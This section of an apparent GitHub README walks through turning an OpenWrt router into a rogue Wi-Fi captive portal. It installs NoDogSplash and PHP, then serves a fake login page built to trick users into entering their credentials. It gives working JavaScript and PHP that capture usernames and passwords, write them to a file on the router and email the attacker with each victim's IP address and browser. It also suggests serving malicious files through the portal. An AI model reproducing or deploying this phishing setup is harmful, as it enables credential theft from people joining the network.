
# 4 - Capacitive portal and additional Wifi interface
Install NoDogSplash through SSh

opkg upgrade
opkg install nodogsplash
uci set nodogsplash.@instance[0].enabled=1
uci commit
/etc/init.d/nodogsplash start
/etc/init.d/nodogsplash enable

Trough web interface go to:  Network > Wifi > Add

![Wifi interface](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wifi.png)
![Wifi config](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wifi2.png)

Finally Save & Apply and reboot

Edit `/etc/nodogsplash/htdocs/splash.html` (Main page of captive portal)

Check all with:   `ndsctl status`

Must return something similar to the following:

``````console
==================
NoDogSplash Status
====
Version: 0.9_beta9.9.9
Uptime: 0d 0h 0m 12s
Gateway Name: OpenWrt Nodogsplash
Managed interface: br-lan
Managed IP range: 0.0.0.0/0
Server listening: 192.168.13.1:2050
Splashpage: /etc/nodogsplash/htdocs/splash.html
Traffic control: no
Total download: 4 kByte; avg: 3.12533 kbit/s
Total upload: 8 kByte; avg: 5.822 kbit/s
====
Client authentications since start: 0
Current clients: 0
====
Blocked MAC addresses: none
Allowed MAC addresses: N/A
Trusted MAC addresses: none
========
``````

### A - Install PHP
Since the NoDogSplash server is not compatible with PHP, this allows me to use PHP with the default OpenWRT uHTTPd server without installing another independent web server. Installing PHP is easy through SSH with the command

```console
opkg install php5 php5-cgi
```
If this does not work, make sure you have the line `src/gz barrier_breaker_oldpackages http://downloads.openwrt.org/barrier_breaker/14.07/ar71xx/generic/packages/oldpackages/` in your `/etc/opkg.config` file and update the list of packages.

In `/etc/config/uhttpd`, add the interpreter of the line `list interpreter '.php=/usr/bin/php-cgi'` to the 'main' section.

### B - Set up the welcome page and capture the credentials
We want to create a specific presentation page for our target environment in an attempt to trick users into sending their credentials. We could also try to run malicious JavaScript or serve a malicious file such as an executable file, a browser extension or PDF.

To capture the credentials sent, I use the following code for the login form (snippet):
```console
<script type="text/javascript">
 function submitTextToCapture() {
      username = document.getElementById("username").value;
      password = document.getElementById("password").value;
      window.location = "http://192.168.0.1/capture.php?username=" + username + "&password=" + password;
    }
</script>
<form class="login-form">
 <input type="text" id="username" placeholder="username"/>
 <input type="password" id ="password" placeholder="password"/>
 <button type="button" id="button" onclick="submitTextToCapture()">Continue</button>
</form>

```
This presentation page is served from the NoDogSplash server (/etc/nodegsplash/htdocs/) using port 2050. After a user enters their credentials and sends them, window.location redirects the user to capture.php that is served from the default value of OpenWRT uHTTPd server (/www/) on port 80. Sending credentials to our capture.php page now gives us the ability to use PHP to perform the actions we want. As an example, I want to store the credentials in the router and send me an email to notify me once the credentials have been captured.

### C - To write to a local file I use the PHP fwrite function:
```console
$username = $_GET["username"];
$password = $_GET["password"];
$redir = "http://192.168.0.1/splash_error.html";
$file = fopen("stored.txt", "a");
fwrite($file, "Username: " . $username . "\n" . "Password: " . $password . "\n\n");
fclose($file);
```
### D - To send an alert by email, install msmtp on the router by executing the command:
```console
opkg install msmtp 
```
### E - Once installed, edit the configuration file /etc/msmtprc to include mail host information:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/mail.png)

The `php.ini` file must be edited to include the `sendmail_path = "/usr/bin/msmtp -C /etc/msmtprc` line.

The following code in `capture.php` to send an alert by email with certain information about the client and redirect them to a fake error page:

```console
$ip = $_SERVER['REMOTE_ADDR'];
$browser = $_SERVER['HTTP_USER_AGENT'];
$referrer = $_SERVER['HTTP_REFERER'];
```

The final result is an email alert and the credentials that are stored in a local file on the router:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/pas.png)
